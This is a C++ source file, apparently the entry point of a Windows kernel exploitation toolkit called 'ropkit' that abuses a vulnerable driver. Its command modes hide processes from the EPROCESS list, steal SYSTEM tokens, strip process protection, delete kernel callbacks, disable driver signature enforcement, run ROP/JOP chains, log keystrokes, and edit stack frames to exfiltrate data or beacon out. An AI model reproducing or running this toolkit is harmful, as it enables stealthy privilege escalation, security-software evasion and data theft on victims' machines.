#include <iostream>
#include <string>
#include "kit.h"
#include <sstream>

using namespace std;
void displayhelp();
Kit* ExploitKit = nullptr;

int main(int argc, char** argv) {
    VulnerableDriver driver;
    ExploitKit = new Kit(driver);

    kerneloffsets offsets = { 0 };

    driver.EnablePrimitives();

    bool interactive = (argc < 2);

    if (!ExploitKit->initoffset('b')) { // b for base
        printf("offsets init failed, likely missing the attached dlls.\n");
        printf("Would you like to attempt to resolve the offsets offline? Would reccomned running in test mode to ensure they are correct with a pc on the same build as the victim.\n 1 for yes, 0 for no.\n");
        printf("WHENEVER you use offline pattern scanning, you ARE in expiremental mode, please just use the DLL's first and online resolving. They are included in releases on github. \n");
        int answer;
        cin >> answer;
        if (answer == 1)ExploitKit->TestPatternScanning('b'); //b for base
        else return 1;
    }
    string s1, s2, s3;
    char* fake_argv[4];

    UINT64 eprocesslocation = driver.GetEPROCESS();
    if (eprocesslocation == 0)
    {
        printf("Need to run as admin, you do not provide an EPROCESS struct. Finding struct now with seDebug\n");
        eprocesslocation = ExploitKit->admineprocess(); // i dont need the return here  but I need the upgrade
    }

    displayhelp();


    do {
        if (interactive) {
            string line;
            // remove newlines
            if (cin.peek() == '\n') cin.ignore();
            getline(cin, line);

            stringstream ss(line);
            ss >> s1 >> s2 >> s3;
            //extract the words for the line

            // dumb way of setting argc lol
            if (!s3.empty()) argc = 4;
            else if (!s2.empty()) argc = 3;
            else argc = 2;
             //assign them to argv variables
            fake_argv[1] = (char*)s1.c_str();
            fake_argv[2] = (char*)s2.c_str();
            fake_argv[3] = (char*)s3.c_str();
            argv = fake_argv;
        }


        string mode = argv[1];
        if (mode == "dummy") {
            ExploitKit->initoffset('r');
            ExploitKit->setuprop();
        }

        else if (mode == "hide" && argc == 3) {
            int pid = stoi(argv[2]);
            printf("[+] If you are going to upgrade token, ensure you use upaddr with the following address.\n");
            UINT64 eprocess = ExploitKit->getprocessbypid(pid); //token here too
            printf("patch by running: .\\ropkit.exe unhide %llx\n", eprocess);
            printf("or upgrade the same pid by running .\\ropkit.exe upaddr %llx\n", eprocess);
            ExploitKit->hideprocessbypid(pid); //token here too
        }


        else if (mode == "unhide" && argc == 3) {
            UINT64 addr = stoull(argv[2], nullptr, 16);
            ExploitKit->unhidebyaddr(addr);
            printf("patched! \n");
        }

        else if (mode == "upgrade" && argc == 3) {
            int pid = stoi(argv[2]);
            ExploitKit->tokenupgrader(pid);
        }

        else if (mode == "upaddr" && argc == 3) {
            UINT64 addr = stoull(argv[2], nullptr, 16);
            ExploitKit->tokenupgradebyaddr(addr);
        }

        else if (mode == "read" && argc == 3) {
            uint64_t addr = stoull(argv[2], nullptr, 16);
            uint8_t buf[64] = { 0 };
            driver.Read((UINT64*)&buf, addr, sizeof(buf));
            for (int i = 0; i < 64; i++) {
                printf("%02X ", buf[i]);
                if ((i + 1) % 16 == 0) printf("\n");
            }
        }

        else if (mode == "write" && argc == 4) {
            UINT64 addr = stoull(argv[2], nullptr, 16);
            UINT64 val = stoull(argv[3], nullptr, 16);
            driver.Write(addr, val);
            printf("[+] Wrote %llx to %llx\n", val, addr);
        }
        else if (mode == "ppl" && argc == 3) {
            UINT64 pid = stoi(argv[2]);
            ExploitKit->removeppl(pid);
        }
        else if (mode == "freeze" && argc == 3) {
            UINT64 pid = stoi(argv[2]);
            ExploitKit->FreezeProcess(pid);
        }
        else if (mode == "unfreeze"&& argc == 3) {
            UINT64 pid = stoi(argv[2]);
            ExploitKit->UnfreezeProcess(pid);
        }
        else if (mode == "zjop" && argc == 3) { //this one spawns a zombie process, so i need this. dont do this on a network drive!
            argv[1] = (char*)"bot";
            driver.CleanUp();
            _execv(argv[0], argv);
        }
        else if (mode == "jop"&& argc == 3) {
            DWORD pid = stoi(argv[2]);
            UINT64 target = ExploitKit->getprocessbypid(pid);
            ExploitKit->setupjop(target);
        }
        else if (mode == "key") {
            ExploitKit->RunHardwareDkomMonitor();
        }
        else if (mode == "callback") {
            ExploitKit->removecallback();
        }
        else if (mode == "dse") {
            printf("Would you like to resolve this structure with reliable online methods or unreliable offline methods? \n 0 for online, 1 for offline. \n");
            int choice;
            cin >> choice;
            if (choice == 0) ExploitKit->initoffset('d');
            if (choice == 1) ExploitKit->TestPatternScanning('d'); 
            ExploitKit->DisableDSE();
        }
        else if (mode == "exit") {
            driver.CleanUp();
            std::exit(0);
        }
        else if (mode == "help") {
            displayhelp();
        }
        else if (mode == "test") {
            ExploitKit->TestPatternScanning('b'); // b for base
        }
        else if (mode == "frame") {
            ExploitKit->initoffset('f'); //for frame mode
            ExploitKit->FrameEdit(); //now offset is good to go
        }
    } while (interactive);

    driver.CleanUp();
    return 0;
}

void displayhelp() {
    printf("Call like so: ropkit.exe mode value. Call with no information to go to interactive mode:\n");
    printf("############################################################\n\n\n");
    printf(" dummy. Calls the rop chain in firstrop.cpp\n");
    printf(" hide pid. Removes your process from EPROCESS linkded list. \n");
    printf(" unhide pid. will fix a process hidden before. need to this before you end this process.\n");
    printf(" upgrade pid. gives u system token\n");
    printf(" upaddr address. gives u system token. req if you already hid the process. Take the token printed after hiding. \n");
    printf(" ppl pid. removes ppl and all protection from a process\n");
    printf(" freeze pid. Executes a syscall via remapping to freeze a pid.\n");
    printf(" unfreeze pid. Executes a syscall via remapping to unfreeze a pid.\n");
    printf(" jop pid. Executes a jop chain to freeze a pid. Can be edited in jop.cpp. This will crash this process.  \n");
    printf(" zjop pid. since jop freezes, this opens a new zombie process to call jop. Does not function without online resolving. \n");
    printf(" key. Starts keylogg monitoring. Works on proxmox keyboard, not sure about usb?  \n");
    printf(" frame. Creates a new dummy thread and edits the stack frame to call ZwOpenFile to exfil data / beacon out.\n");
    printf(" callback. Deletes kernel callbacks.   \n");
    printf(" dse. Disabled driver signing enforecement. \n");
    printf(" read address. reads an address. \n");
    printf(" write address value. what do u think.\n");
    printf(" exit. Exits, required for interactive mode if your exploit requires cleanup.\n ");
    printf(" help. Displays this message. \n");
    printf("\n\n############################################################\n");
}